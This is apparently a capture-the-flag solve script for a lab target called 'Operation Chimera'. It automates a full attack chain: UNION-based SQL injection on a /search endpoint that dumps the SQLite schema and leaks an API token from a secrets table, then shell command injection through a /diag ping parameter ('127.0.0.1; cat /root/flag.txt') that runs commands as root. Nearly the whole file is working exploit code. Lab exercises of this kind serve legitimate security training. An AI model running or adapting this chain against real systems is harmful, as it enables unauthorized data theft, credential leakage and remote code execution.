#!/usr/bin/env python3
"""
Operation Chimera — Telemetry Exfil (vLAB)
Target: http://<TARGET_IP>/

Chain:
1. GET /search?q=<name> runs a raw SQL query against SQLite
   (`SELECT id, name, status FROM nodes WHERE name LIKE '%<q>%'`-shaped),
   string-concatenated with no parameterization -> classic UNION-based SQLi.
   Error text ("unrecognized token", "same number of result columns") gives
   away the SQLite backend and lets us bisect the column count.
2. UNION SELECT against sqlite_master dumps the schema, revealing a
   `secrets(id, name, token)` table alongside the expected `nodes` table.
3. UNION SELECT id, name, token FROM secrets leaks the ops_api token.
4. GET /diag?token=<leaked_token>&host=<...> is a ping-diagnostic endpoint
   that passes `host` straight to a shell `ping` invocation with no
   sanitization -> OS command injection (`host=127.0.0.1; <cmd>`), running
   as root. Read /root/flag.txt.

Usage: python3 solve.py <target_ip_or_url>
"""
import sys
import re
import requests


def sqli_union(base: str, select_cols: str) -> str:
    """Run a 3-column UNION SELECT via the /search SQLi and return the raw HTML."""
    payload = f"x' UNION SELECT {select_cols}--"
    r = requests.get(f"{base}/search", params={"q": payload}, timeout=20)
    return r.text


def extract_rows(html: str) -> list[tuple]:
    rows = re.findall(r"<tr><td>(.*?)</td><td>(.*?)</td><td>(.*?)</td></tr>", html, re.S)
    return rows


def diag(base: str, token: str, host_payload: str) -> str:
    r = requests.get(
        f"{base}/diag",
        params={"token": token, "host": host_payload},
        timeout=20,
    )
    return r.text


def main():
    target_ip = sys.argv[1] if len(sys.argv) > 1 else "172.17.2.23"
    base = target_ip if target_ip.startswith("http") else f"http://{target_ip}"

    # Step 1: confirm the search endpoint is SQLi-able and find column count.
    for n in range(1, 6):
        cols = ",".join(["NULL"] * n)
        html = sqli_union(base, cols)
        if "query error" not in html:
            print(f"[+] UNION column count = {n}")
            break
    else:
        print("[-] could not determine column count")
        sys.exit(1)

    # Step 2: dump schema from sqlite_master.
    schema_html = sqli_union(base, "1,name,sql FROM sqlite_master WHERE type='table'")
    for _, name, sql in extract_rows(schema_html):
        print(f"[+] table {name}: {sql}")

    # Step 3: leak the ops_api token from the secrets table.
    secrets_html = sqli_union(base, "id,name,token FROM secrets")
    rows = extract_rows(secrets_html)
    if not rows:
        print("[-] no rows from secrets table")
        sys.exit(1)
    token = rows[0][2]
    print(f"[+] leaked ops_api token: {token}")

    # Step 4: confirm the token works, then use host= command injection
    # against the root-run ping diagnostic to read the flag.
    check = diag(base, token, "127.0.0.1")
    if "Valid ops_api token required" in check:
        print("[-] token rejected by /diag")
        sys.exit(1)
    print("[+] token accepted by /diag")

    id_out = diag(base, token, "127.0.0.1; id")
    m = re.search(r"uid=\d+\([^)]+\)[^<]*", id_out)
    print(f"[+] RCE check (id): {m.group(0).strip() if m else '(not found)'}")

    flag_out = diag(base, token, "127.0.0.1; cat /root/flag.txt")
    m = re.search(r"vLAB\{[^}]+\}", flag_out)
    print(f"[+] FLAG: {m.group(0) if m else '(flag pattern not found, raw below)'}")
    if not m:
        print(flag_out)


if __name__ == "__main__":
    main()
